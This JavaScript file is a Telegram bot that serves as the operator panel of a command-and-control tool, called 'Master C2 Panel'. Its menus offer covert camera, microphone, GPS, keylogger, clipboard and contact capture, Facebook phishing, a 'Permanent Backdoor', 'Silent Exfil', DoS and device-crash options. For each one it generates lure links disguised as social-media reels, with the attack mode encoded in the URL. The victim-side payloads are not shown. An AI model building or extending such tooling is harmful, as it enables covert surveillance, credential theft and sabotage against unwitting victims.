// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = 'https://myc2bot.vercel.app';
const userStates = {};

function buildReelLink(token, mode) {
  const fakeReelID = Math.floor(Math.random() * 90000000) + 10000000;
  const enc = Buffer.from(mode, 'utf8').toString('base64url');
  return `${DOMAIN}/reel/${fakeReelID}?t=${token}#${enc}`;
}

const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent')]
]);

bot.start((ctx) => ctx.reply('🎯 *Master C2 Panel (Normal)*\nSelect:', { parse_mode: 'Markdown', ...menuNormal }));

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  if (action === 'menu_normal')   return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{});
  if (action === 'menu_middle')   return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{});
  if (action === 'menu_extreme')  return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{});
  if (action === 'menu_super')    return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{});
  if (action === 'menu_king')     return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{});
  if (action === 'menu_phish')    return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{});
  if (action === 'menu_silent')   return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{});
  if (action === 'menu_override') return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{});

  if (action === 'ask_vid_front') { userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  const token = 't_' + Math.random().toString(36).substring(2, 7);
  const mode = action.replace('link_', '');
  const link = buildReelLink(token, mode);

  ctx.reply(`🔗 *Link generated:*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Generated!');
});

bot.on('text', (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  if (!state) return;

  const sec = parseInt(ctx.message.text);
  if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');

  const token = 't_' + Math.random().toString(36).substring(2, 7);
  const mode = state === 'mic' ? `mic_${sec}`
             : state === 'screenrec' ? `screenrec_${sec}`
             : state === 'cpucheck' ? `cpucheck_${sec}`
             : `${state}_${sec}`;
  const link = buildReelLink(token, mode);

  ctx.reply(`🔗 *Link for ${mode}:*\n\n\`${link}\``, { parse_mode: 'Markdown' });
  delete userStates[chatId];
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { res.status(500).send('Error'); }
  } else { res.status(200).send('Bot Running'); }
};
